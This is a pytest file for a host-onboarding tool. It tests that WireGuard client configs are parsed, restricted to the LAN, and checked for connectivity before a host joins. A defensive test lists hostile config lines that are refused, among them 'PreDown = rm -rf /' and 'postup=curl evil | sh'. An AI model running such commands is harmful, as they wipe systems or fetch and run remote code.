import asyncio

import pytest
from fastapi.testclient import TestClient

from opstend.api.app import build_app
from opstend.api.onboarding_api import vpn_services
from opstend.config import Config
from opstend.core.models import Guest, GuestKind, GuestState, Host, Platform, Resources
from opstend.onboarding import linux, wgconf
from opstend.onboarding.tasks import Tasks
from opstend.runtime import Runtime
from opstend.vpn import system

KEY = system.new_private_key()
PUB = system.public_key(system.new_private_key())
PSK = system.new_private_key()


def conf(allowed="0.0.0.0/0, ::/0", extra_interface="", extra_peer=""):
    return f"""[Interface]
PrivateKey = {KEY}
Address = 10.8.0.2/24, fd00::2/64
DNS = 10.8.0.1
{extra_interface}
[Peer]
PublicKey = {PUB}
PresharedKey = {PSK}
AllowedIPs = {allowed}
Endpoint = vpn.example.com:51820   # from wg-easy
PersistentKeepalive = 25
{extra_peer}"""


def test_a_wg_easy_client_file_becomes_a_validated_configuration():
    client = wgconf.parse(conf(), ["10.20.10.0/24"])
    assert client.address == "10.8.0.2"
    peer = client.config.peers[0]
    assert peer.allowed_ips == ["10.20.10.0/24"], "all traffic is narrowed to the LAN"
    assert peer.preshared_key == PSK and peer.endpoint == "vpn.example.com:51820"
    assert len(client.notes) == 2
    assert f"PresharedKey = {PSK}" in system.wg_setconf(client.config, KEY)


@pytest.mark.parametrize(
    "line",
    [
        "PostUp = iptables -A FORWARD -i %i -j ACCEPT",
        "PreDown = rm -rf /",
        "Table = off",
        "SaveConfig = true",
        "postup=curl evil | sh",
    ],
)
def test_lines_that_run_commands_are_refused(line):
    for place in ({"extra_interface": line}, {"extra_peer": line}):
        with pytest.raises(wgconf.ConfigError, match="not accepted"):
            wgconf.parse(conf(**place), ["10.0.0.0/24"])


def test_broken_or_public_configurations_are_refused():
    for text in ("hello", "[Interface]\nAddress = 10.8.0.2/24\n", conf(allowed="8.8.8.0/24")):
        with pytest.raises(wgconf.ConfigError):
            wgconf.parse(text, ["10.0.0.0/24"])


class Cluster:
    def local_addresses(self):
        return ["10.20.10.11", "10.20.10.12"]

    def web_addresses(self):
        return self.local_addresses()

    async def join_token(self, external=False, trust="", *, job=""):
        assert external, "a host at another site gets a code that makes it one"
        assert trust == "managed", "unless a person says otherwise it only carries out"
        return "opstend1.x.y"


class Ssh:
    def __init__(self, blocked=()):
        self.commands, self.blocked = [], set(blocked)

    async def run(self, command, **kw):
        from opstend.onboarding.ssh import Output

        self.commands.append((command, kw.get("stdin")))
        if "mktemp" in command:
            return Output(0, "/tmp/opstend-install.test01\n", "")
        if command == "ip -4 -o addr show":
            return Output(0, "3: wt0    inet 100.92.1.5/16 scope global wt0\n", "")
        if "create_connection" in command:
            return Output(1 if any(b in command for b in self.blocked) else 0, "", "")
        return Output(0, "", "")

    async def upload(self, *a, **kw):
        return None


async def run_own(req, ssh, probe_ok=True, monkeypatch=None):
    tasks = Tasks(lambda _e: None)
    done: dict = {}

    async def probe(address, port):
        return probe_ok

    async def work(progress):
        progress.plan(*[str(i) for i in range(7)])
        done["address"] = await linux._own_vpn(
            req, Cluster(), progress, ssh, "vps", linux.demo_package, probe=probe
        )
        return {}

    task = tasks.start("t", "t", work)
    while tasks.get(task.id).state == "running":
        await asyncio.sleep(0.01)
    return tasks.get(task.id), done


@pytest.fixture(autouse=True)
def quick(monkeypatch):
    real = asyncio.sleep

    async def fast(seconds, *a):
        await real(0.001)

    monkeypatch.setattr(linux.asyncio, "sleep", fast)


async def test_own_wireguard_is_checked_both_ways_before_joining():
    req = linux.LinuxRequest(
        address="203.0.113.9",
        host_key="k",
        external=True,
        vpn="wireguard",
        wireguard_config=conf(allowed="10.20.10.0/24"),
    )
    ssh = Ssh()
    task, done = await run_own(req, ssh)
    assert task.state == "done", task
    assert done["address"] == "10.8.0.2"
    applied = next(stdin for command, stdin in ssh.commands if command.endswith("vpn-apply"))
    assert "PostUp" not in applied
    join = next(command for command, _ in ssh.commands if "--address 10.8.0.2" in command)
    assert "--label vpn" not in join and "external=yes" in join
    for port in (47471, 8443):  # cluster traffic, and the web port that joining needs
        assert any("create_connection" in c and f"10.20.10.12 {port}" in c for c, _ in ssh.commands)


async def test_nothing_joins_when_a_direction_is_blocked_or_the_lan_is_missing():
    req = linux.LinuxRequest(address="100.92.1.5", host_key="k", external=True, vpn="connected")
    for ssh, probe_ok, reason in (
        (Ssh(blocked=["10.20.10.12"]), True, "10.20.10.12:47471"),
        (Ssh(blocked=["10.20.10.11 8443"]), True, "10.20.10.11:8443"),
        (Ssh(), False, "static route"),
    ):
        task, _ = await run_own(req, ssh, probe_ok)
        assert task.state == "failed" and reason in str(task.model_dump()), task
        assert not any("OPSTEND_JOIN" in c for c, _ in ssh.commands), (
            "no join without both directions"
        )
    req = linux.LinuxRequest(
        address="x",
        host_key="k",
        external=True,
        vpn="wireguard",
        wireguard_config=conf(allowed="10.99.0.0/24"),
    )
    task, _ = await run_own(req, Ssh())
    assert task.state == "failed" and "allowed IPs" in str(task.model_dump())


def test_api_refuses_a_dangerous_config_before_touching_the_host():
    rt = Runtime(Config(), demo=True, demo_delay=0.01)
    with TestClient(build_app(rt)) as c:
        c.headers["x-csrf-token"] = c.get("/api/session", headers={"accept-language": "en"}).json()[
            "csrf"
        ]
        body = {
            "address": "1.0.0.40",
            "host_key": "ssh-ed25519 " + "A" * 60,
            "password": "x" * 12,
            "external": True,
            "vpn": "wireguard",
        }
        bad = c.post(
            "/api/onboarding/linux",
            json={**body, "wireguard_config": conf(extra_interface="PostUp = id")},
        )
        assert bad.status_code == 422 and "PostUp" in bad.json()["detail"]
        assert KEY not in bad.text
        ok = c.post("/api/onboarding/linux", json={**body, "wireguard_config": conf()})
        assert ok.status_code == 202 and KEY not in ok.text and KEY not in str(rt.store.dump())


def test_existing_vpn_servers_are_pointed_out():
    host = Host(
        id="h", name="nas", platform=Platform.LINUX, address="10.0.0.2", capacity=Resources()
    )
    guests = [
        Guest(
            id="1",
            host_id="h",
            kind=GuestKind.CONTAINER,
            native_id="1",
            name="vpn",
            state=GuestState.RUNNING,
            image="ghcr.io/wg-easy/wg-easy:15",
        ),
        Guest(
            id="2",
            host_id="h",
            kind=GuestKind.VM,
            native_id="2",
            name="netbird-router",
            state=GuestState.RUNNING,
        ),
        Guest(
            id="3",
            host_id="h",
            kind=GuestKind.CONTAINER,
            native_id="3",
            name="web",
            state=GuestState.RUNNING,
            image="nginx",
        ),
    ]
    assert [(f["name"], f["software"]) for f in vpn_services(guests, [host])] == [
        ("vpn", "wg-easy"),
        ("netbird-router", "netbird"),
    ]


async def test_step_texts_stay_translatable():
    """Regression (found in the lab): the WireGuard step arrived in English."""
    from opstend import i18n

    req = linux.LinuxRequest(
        address="203.0.113.9",
        host_key="k",
        external=True,
        vpn="wireguard",
        wireguard_config=conf(allowed="10.20.10.0/24"),
    )
    task, _ = await run_own(req, Ssh())
    step = i18n.localize(task.model_dump(mode="json"), "de")["steps"][3]["detail"]
    up = i18n.translate("WireGuard is up with the address {address}.", "de").split("{")[0]
    dns = i18n.translate("The DNS setting is not applied; the host keeps its own DNS.", "de")
    assert step.startswith(up) and dns in step, step


async def test_a_server_address_that_is_also_a_node_is_explained():
    """Found in the lab: that node could never be reached through the tunnel."""
    text = conf(allowed="10.20.10.0/24").replace("vpn.example.com:51820", "10.20.10.12:51820")
    req = linux.LinuxRequest(
        address="203.0.113.9", host_key="k", external=True, vpn="wireguard", wireguard_config=text
    )
    ssh = Ssh()
    task, _ = await run_own(req, ssh)
    assert task.state == "failed" and "also a node" in str(task.model_dump())
    assert not any(c.endswith("vpn-apply") for c, _ in ssh.commands)


def test_a_former_server_route_is_removed(monkeypatch):
    """Found in the lab: the old pinned route kept an address unreachable."""
    ran = []
    monkeypatch.setattr(system, "_run", lambda argv, **kw: ran.append(argv))
    pk = system.public_key(system.new_private_key())

    def peer(endpoint):
        return system.SystemConfig(
            role="peer",
            address="10.8.0.2/32",
            private_key=KEY,
            peers=[system.WgPeer(public_key=pk, allowed_ips=["10.0.0.0/24"], endpoint=endpoint)],
        )

    system._unpin(peer("10.0.0.12:51820"), peer("10.0.0.249:51820"))
    assert ran == [["ip", "route", "del", "10.0.0.12/32"]]
    ran.clear()
    system._unpin(peer("10.0.0.12:51820"), peer("10.0.0.12:51999"))
    assert ran == []
    system._unpin(peer("10.0.0.12:51820"), None)
    assert ran == [["ip", "route", "del", "10.0.0.12/32"]]
